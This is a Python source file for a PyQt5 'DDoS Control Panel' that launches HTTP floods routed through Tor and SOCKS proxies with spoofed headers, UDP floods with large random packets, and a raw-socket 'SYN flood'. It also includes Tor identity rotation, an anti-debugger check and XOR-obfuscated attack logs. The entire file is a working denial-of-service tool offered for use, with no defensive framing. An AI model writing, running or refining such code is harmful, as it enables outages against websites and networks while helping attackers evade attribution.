import sys
import asyncio
import aiohttp
import random
import json
import base64
import ctypes
import platform
import socket
import ssl
from datetime import datetime
from PyQt5.QtCore import Qt, QThread, pyqtSignal, QPropertyAnimation, QPoint, QTimer
from PyQt5.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QLabel, QLineEdit,
    QPushButton, QTextEdit, QHBoxLayout, QMessageBox, QProgressBar,
    QSplashScreen, QGraphicsOpacityEffect, QCheckBox, QFormLayout, QSpinBox, QTabWidget
)
from PyQt5.QtGui import QFont, QPixmap, QColor

import socks  # PySocks
from stem.control import Controller
from stem import Signal

from aiohttp_socks import ProxyConnector

# ----------------- Tor Controller -----------------
class TorController:
    def __init__(self, control_port=9051, password=None):
        self.control_port = control_port
        self.password = password
        self.controller = None

    def connect(self):
        try:
            self.controller = Controller.from_port(port=self.control_port)
            if self.password:
                self.controller.authenticate(password=self.password)
            else:
                self.controller.authenticate()
            return True
        except Exception as e:
            print(f"Tor connection error: {e}")
            return False

    def renew_identity(self):
        if self.controller:
            self.controller.signal(Signal.NEWNYM)
            print("Tor identity renewed")

    def close(self):
        if self.controller:
            self.controller.close()


# ----------------- Anti Debugger -----------------
def is_debugger_present():
    if platform.system() == "Windows":
        try:
            return ctypes.windll.kernel32.IsDebuggerPresent() != 0
        except:
            return False
    return False


# ----------------- Encryption for logs -----------------
def simple_encrypt(text, key='blackhat'):
    key_len = len(key)
    encrypted = ''.join(chr(ord(c) ^ ord(key[i % key_len])) for i, c in enumerate(text))
    return base64.b64encode(encrypted.encode()).decode()


# ----------------- User agents and proxies -----------------
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/115.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:111.0) Gecko/20100101 Firefox/111.0",
    "Mozilla/5.0 (Linux; Android 14; SM-G991B) AppleWebKit/537.36 Chrome/115.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Version/17.0 Mobile/15E148 Safari/604.1",
]

PROXIES = [
    "socks5://127.0.0.1:9050",
    "socks5://127.0.0.1:1080",
    # ممكن تزيد proxies هنا
]


def random_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": random.choice([
            "application/json, text/plain, */*",
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
        ]),
        "Accept-Language": random.choice(["en-US,en;q=0.9", "fr-FR,fr;q=0.8", "ar-MA,ar;q=0.7"]),
        "Cache-Control": "no-cache",
        "Pragma": "no-cache",
        "Connection": "keep-alive",
        "X-Requested-With": random.choice(["XMLHttpRequest", "Fetch"]),
        "Origin": random.choice(["https://google.com", "https://facebook.com", "https://twitter.com"]),
    }


def fake_payload():
    keys = ["user", "username", "login", "account", "id", "token"]
    actions = ["login", "get", "update", "fetch", "post", "delete"]
    payload = {
        random.choice(keys): random.choice(["admin", "guest", "root", "user123", "blackhat"]),
        "pass": str(random.randint(100000, 999999)),
        "action": random.choice(actions),
        "timestamp": datetime.now().isoformat()
    }
    payload["extra"] = ''.join(random.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789", k=64))
    return json.dumps(payload)


# ----------------- TCP SYN Flood Attack Thread -----------------
class TCPSYNFloodThread(QThread):
    log_signal = pyqtSignal(str)
    stats_signal = pyqtSignal(int, int, int, float)

    def __init__(self, target_ip, target_port, packets, max_duration):
        super().__init__()
        self.target_ip = target_ip
        self.target_port = target_port
        self.packets = packets
        self.max_duration = max_duration
        self._running = True
        self.sent = 0
        self.failed = 0
        self.start_time = None

    def run(self):
        self.start_time = datetime.now()
        try:
            while self._running and self.sent < self.packets:
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                try:
                    sock.sendto(b"X" * 60, (self.target_ip, self.target_port))
                    self.sent += 1
                    self.log_signal.emit(f"Sent SYN packet {self.sent}")
                except Exception as e:
                    self.failed += 1
                    self.log_signal.emit(f"SYN packet send failed: {e}")
                sock.close()
                elapsed = (datetime.now() - self.start_time).total_seconds()
                pps = self.sent / elapsed if elapsed > 0 else 0
                self.stats_signal.emit(self.sent, self.failed, self.sent + self.failed, pps)
        except Exception as e:
            self.log_signal.emit(f"TCP SYN flood error: {e}")

    def stop(self):
        self._running = False
        self.log_signal.emit("TCP SYN flood stopped")


# ----------------- UDP Flood Attack Thread -----------------
class UDPAttackThread(QThread):
    log_signal = pyqtSignal(str)
    stats_signal = pyqtSignal(int, int, int, float)

    def __init__(self, target_ip, target_port, min_packet_size, max_packet_size, packet_count, max_duration):
        super().__init__()
        self.target_ip = target_ip
        self.target_port = target_port
        self.min_packet_size = min_packet_size
        self.max_packet_size = max_packet_size
        self.packet_count = packet_count
        self.max_duration = max_duration
        self._running = True
        self.sent = 0
        self.errors = 0
        self.start_time = None

    def run(self):
        self.start_time = datetime.now()
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            while self._running and self.sent < self.packet_count:
                size = random.randint(self.min_packet_size, self.max_packet_size)
                data = random._urandom(size)
                try:
                    sock.sendto(data, (self.target_ip, self.target_port))
                    self.sent += 1
                    self.log_signal.emit(f"Sent UDP packet size {size} bytes ({self.sent})")
                except Exception as e:
                    self.errors += 1
                    self.log_signal.emit(f"UDP send error: {e}")
                elapsed = (datetime.now() - self.start_time).total_seconds()
                pps = self.sent / elapsed if elapsed > 0 else 0
                self.stats_signal.emit(self.sent, self.errors, int(elapsed), pps)
        except Exception as e:
            self.log_signal.emit(f"UDP attack error: {e}")
        sock.close()

    def stop(self):
        self._running = False
        self.log_signal.emit("UDP attack stopped")


# ----------------- HTTP Attack Thread (asyncio + proxies) -----------------
class HttpAttackThread(QThread):
    log_signal = pyqtSignal(str)
    stats_signal = pyqtSignal(int, int, int, float)

    def __init__(self, url, requests_count, concurrency, max_duration, use_proxies):
        super().__init__()
        self.url = url
        self.requests_count = requests_count
        self.concurrency = concurrency
        self.max_duration = max_duration
        self.use_proxies = use_proxies
        self._running = True
        self.success = 0
        self.fail = 0
        self.attempts = 0
        self.start_time = None
        self.log_file = open("attack_log.enc", "a")

        self.ssl_context = ssl.create_default_context()
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE

    async def send_request(self, session, sem, proxy_url=None):
        async with sem:
            if not self._running:
                return
            elapsed_time = (datetime.now() - self.start_time).total_seconds()
            if elapsed_time > self.max_duration:
                self.log("HTTP attack time expired")
                self._running = False
                return
            headers = random_headers()
            try:
                if proxy_url:
                    connector = ProxyConnector.from_url(proxy_url)
                    async with aiohttp.ClientSession(connector=connector, headers=headers) as session:
                        async with session.get(self.url, ssl=self.ssl_context, timeout=10) as resp:
                            self.success += 1
                            self.log(f"HTTP Success ({resp.status}) via {proxy_url}")
                else:
                    async with aiohttp.ClientSession(headers=headers) as session:
                        async with session.get(self.url, ssl=self.ssl_context, timeout=10) as resp:
                            self.success += 1
                            self.log(f"HTTP Success ({resp.status}) direct")
            except Exception as e:
                self.fail += 1
                self.log(f"HTTP Fail: {e}")
            self.attempts += 1
            rps = self.success / max(1, elapsed_time)
            self.stats_signal.emit(self.success, self.fail, self.attempts, rps)

    async def attack(self):
        self.start_time = datetime.now()
        sem = asyncio.Semaphore(self.concurrency)
        tasks = []
        for i in range(self.requests_count):
            if not self._running:
                break
            proxy = None
            if self.use_proxies:
                proxy = random.choice(PROXIES)
            tasks.append(self.send_request(None, sem, proxy))
        await asyncio.gather(*tasks)

    def run(self):
        if not self.url:
            self.log_signal.emit("Invalid URL")
            return
        self._running = True
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(self.attack())
        self.log_signal.emit("HTTP attack finished")
        self.log_file.close()

    def stop(self):
        self._running = False
        self.log_signal.emit("HTTP attack stopped")

    def log(self, text):
        self.log_signal.emit(text)
        encrypted = simple_encrypt(text)
        self.log_file.write(encrypted + "\n")
        self.log_file.flush()


# ----------------- Main Window -----------------
class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("I.S.A V2.0")
        self.setGeometry(300, 150, 950, 850)
        self.setStyleSheet("background-color: #111; color: #f44336; font-family: Consolas;")

        self.tor_controller = TorController()
        self.http_attack_thread = None
        self.udp_attack_thread = None
        self.tcp_syn_thread = None

        main_layout = QVBoxLayout()

        title = QLabel("I.S.A DDoS Control Panel")
        title.setFont(QFont("Consolas", 28, QFont.Bold))
        title.setAlignment(Qt.AlignCenter)
        title.setStyleSheet("color: rgba(255, 50, 50, 220);")
        main_layout.addWidget(title)

        # Tabs container
        self.tabs = QTabWidget()
        self.tabs.setStyleSheet("""
            QTabBar::tab { height: 30px; width: 150px; font-weight: bold; }
            QTabWidget::pane { border: 1px solid #f44336; }
        """)

        # HTTP tab
        self.http_tab = QWidget()
        self.http_layout = QFormLayout()
        self.url_input = QLineEdit()
        self.requests_input = QSpinBox()
        self.requests_input.setRange(1, 100000)
        self.requests_input.setValue(2000)
        self.concurrency_input = QSpinBox()
        self.concurrency_input.setRange(1, 1000)
        self.concurrency_input.setValue(50)
        self.duration_input = QSpinBox()
        self.duration_input.setRange(1, 3600)
        self.duration_input.setValue(120)
        self.use_proxies_checkbox = QCheckBox("Use Proxies (Tor/SOCKS5/HTTP)")
        self.use_proxies_checkbox.setChecked(True)

        self.http_layout.addRow("Target URL:", self.url_input)
        self.http_layout.addRow("Requests:", self.requests_input)
        self.http_layout.addRow("Concurrency:", self.concurrency_input)
        self.http_layout.addRow("Duration (s):", self.duration_input)
        self.http_layout.addRow("", self.use_proxies_checkbox)

        self.http_tab.setLayout(self.http_layout)
        self.tabs.addTab(self.http_tab, "HTTP Attack")

        # UDP tab
        self.udp_tab = QWidget()
        self.udp_layout = QFormLayout()
        self.udp_ip_input = QLineEdit()
        self.udp_port_input = QSpinBox()
        self.udp_port_input.setRange(1, 65535)
        self.udp_min_size_input = QSpinBox()
        self.udp_min_size_input.setRange(1, 65507)
        self.udp_min_size_input.setValue(1024)
        self.udp_max_size_input = QSpinBox()
        self.udp_max_size_input.setRange(1, 65507)
        self.udp_max_size_input.setValue(65507)
        self.udp_packet_count_input = QSpinBox()
        self.udp_packet_count_input.setRange(1, 1000000)
        self.udp_packet_count_input.setValue(10000)
        self.udp_duration_input = QSpinBox()
        self.udp_duration_input.setRange(1, 3600)
        self.udp_duration_input.setValue(120)

        self.udp_layout.addRow("Target IP:", self.udp_ip_input)
        self.udp_layout.addRow("Target Port:", self.udp_port_input)
        self.udp_layout.addRow("Min Packet Size:", self.udp_min_size_input)
        self.udp_layout.addRow("Max Packet Size:", self.udp_max_size_input)
        self.udp_layout.addRow("Packet Count:", self.udp_packet_count_input)
        self.udp_layout.addRow("Duration (s):", self.udp_duration_input)

        self.udp_tab.setLayout(self.udp_layout)
        self.tabs.addTab(self.udp_tab, "UDP Attack")

        # TCP SYN tab
        self.tcp_tab = QWidget()
        self.tcp_layout = QFormLayout()
        self.tcp_ip_input = QLineEdit()
        self.tcp_port_input = QSpinBox()
        self.tcp_port_input.setRange(1, 65535)
        self.tcp_packet_count_input = QSpinBox()
        self.tcp_packet_count_input.setRange(1, 1000000)
        self.tcp_packet_count_input.setValue(10000)
        self.tcp_duration_input = QSpinBox()
        self.tcp_duration_input.setRange(1, 3600)
        self.tcp_duration_input.setValue(120)

        self.tcp_layout.addRow("Target IP:", self.tcp_ip_input)
        self.tcp_layout.addRow("Target Port:", self.tcp_port_input)
        self.tcp_layout.addRow("Packet Count:", self.tcp_packet_count_input)
        self.tcp_layout.addRow("Duration (s):", self.tcp_duration_input)

        self.tcp_tab.setLayout(self.tcp_layout)
        self.tabs.addTab(self.tcp_tab, "TCP SYN Attack")

        main_layout.addWidget(self.tabs)

        # Log output
        self.log_output = QTextEdit()
        self.log_output.setReadOnly(True)
        self.log_output.setStyleSheet("background-color:#000; color:#0f0; font-family: Consolas;")
        main_layout.addWidget(self.log_output)

        # Progress bar
        self.progress_bar = QProgressBar()
        self.progress_bar.setMaximum(100)
        self.progress_bar.setStyleSheet("""
            QProgressBar {
                border: 2px solid #f44336;
                border-radius: 5px;
                color: #f44336;
                text-align: center;
            }
            QProgressBar::chunk {
                background-color: #f44336;
                width: 20px;
            }
        """)
        main_layout.addWidget(self.progress_bar)

        # Buttons layout
        buttons_layout = QHBoxLayout()

        self.start_btn = QPushButton("Start Attack")
        self.stop_btn = QPushButton("Stop Attack")
        self.stop_btn.setEnabled(False)

        buttons_layout.addWidget(self.start_btn)
        buttons_layout.addWidget(self.stop_btn)

        main_layout.addLayout(buttons_layout)

        container = QWidget()
        container.setLayout(main_layout)
        self.setCentralWidget(container)

        # Connect buttons
        self.start_btn.clicked.connect(self.start_attack)
        self.stop_btn.clicked.connect(self.stop_attack)

    def log(self, text):
        self.log_output.append(text)

    def start_attack(self):
        current_tab = self.tabs.currentIndex()
        if current_tab == 0:  # HTTP
            self.start_http_attack()
        elif current_tab == 1:  # UDP
            self.start_udp_attack()
        elif current_tab == 2:  # TCP SYN
            self.start_tcp_attack()

    def stop_attack(self):
        current_tab = self.tabs.currentIndex()
        if current_tab == 0 and self.http_attack_thread:
            self.http_attack_thread.stop()
            self.http_attack_thread.wait()
            self.log("HTTP Attack stopped.")
        elif current_tab == 1 and self.udp_attack_thread:
            self.udp_attack_thread.stop()
            self.udp_attack_thread.wait()
            self.log("UDP Attack stopped.")
        elif current_tab == 2 and self.tcp_syn_thread:
            self.tcp_syn_thread.stop()
            self.tcp_syn_thread.wait()
            self.log("TCP SYN Attack stopped.")

        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)

    def start_http_attack(self):
        url = self.url_input.text().strip()
        if not url.startswith("http://") and not url.startswith("https://"):
            QMessageBox.warning(self, "Input Error", "Please enter a valid HTTP/HTTPS URL")
            return
        requests_count = self.requests_input.value()
        concurrency = self.concurrency_input.value()
        duration = self.duration_input.value()
        use_proxies = self.use_proxies_checkbox.isChecked()

        self.http_attack_thread = HttpAttackThread(url, requests_count, concurrency, duration, use_proxies)
        self.http_attack_thread.log_signal.connect(self.log)
        self.http_attack_thread.stats_signal.connect(self.update_progress_http)
        self.http_attack_thread.start()
        self.log("HTTP Attack started.")
        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)

    def update_progress_http(self, success, fail, total, rps):
        percent = int((total / max(1, self.requests_input.value())) * 100)
        self.progress_bar.setValue(min(percent, 100))
        self.log(f"HTTP - Success: {success}, Fail: {fail}, Total: {total}, RPS: {rps:.2f}")

    def start_udp_attack(self):
        ip = self.udp_ip_input.text().strip()
        port = self.udp_port_input.value()
        min_size = self.udp_min_size_input.value()
        max_size = self.udp_max_size_input.value()
        packet_count = self.udp_packet_count_input.value()
        duration = self.udp_duration_input.value()

        self.udp_attack_thread = UDPAttackThread(ip, port, min_size, max_size, packet_count, duration)
        self.udp_attack_thread.log_signal.connect(self.log)
        self.udp_attack_thread.stats_signal.connect(self.update_progress_udp)
        self.udp_attack_thread.start()
        self.log("UDP Attack started.")
        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)

    def update_progress_udp(self, sent, errors, elapsed, pps):
        self.log(f"UDP - Sent: {sent}, Errors: {errors}, Elapsed: {elapsed}s, PPS: {pps:.2f}")

    def start_tcp_attack(self):
        ip = self.tcp_ip_input.text().strip()
        port = self.tcp_port_input.value()
        packet_count = self.tcp_packet_count_input.value()
        duration = self.tcp_duration_input.value()

        self.tcp_syn_thread = TCPSYNFloodThread(ip, port, packet_count, duration)
        self.tcp_syn_thread.log_signal.connect(self.log)
        self.tcp_syn_thread.stats_signal.connect(self.update_progress_tcp)
        self.tcp_syn_thread.start()
        self.log("TCP SYN Attack started.")
        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)

    def update_progress_tcp(self, sent, failed, total, pps):
        self.log(f"TCP SYN - Sent: {sent}, Failed: {failed}, Total: {total}, PPS: {pps:.2f}")


# --------- Animated Splash Screen -----------

class AnimatedSplashScreen(QSplashScreen):
    def __init__(self):
        super().__init__()
        self.setWindowFlags(Qt.WindowStaysOnTopHint | Qt.FramelessWindowHint)
        self.setStyleSheet("background-color: black;")

        self.label = QLabel("I.S.A", self)
        self.label.setStyleSheet("color: red; font-size: 72px; font-weight: bold;")
        self.label.setAlignment(Qt.AlignCenter)

        self.resize(400, 200)
        self.label.setGeometry(0, 0, 400, 200)
        self.center()

        self.opacity_effect = QGraphicsOpacityEffect(self.label)
        self.label.setGraphicsEffect(self.opacity_effect)

        self.animation = QPropertyAnimation(self.opacity_effect, b"opacity")
        self.animation.setDuration(1500)
        self.animation.setStartValue(0.0)
        self.animation.setEndValue(1.0)
        self.animation.setLoopCount(3)
        self.animation.finished.connect(self.animation_finished)
        self.animation.start()

    def center(self):
        qr = self.frameGeometry()
        cp = QApplication.primaryScreen().availableGeometry().center()
        qr.moveCenter(cp)
        self.move(qr.topLeft())

    def animation_finished(self):
        self.close()
        self.main_window = MainWindow()
        self.main_window.show()


# ----------------- Run Application -----------------
if __name__ == "__main__":
    app = QApplication(sys.argv)

    splash = AnimatedSplashScreen() 
    splash.show()

    sys.exit(app.exec())
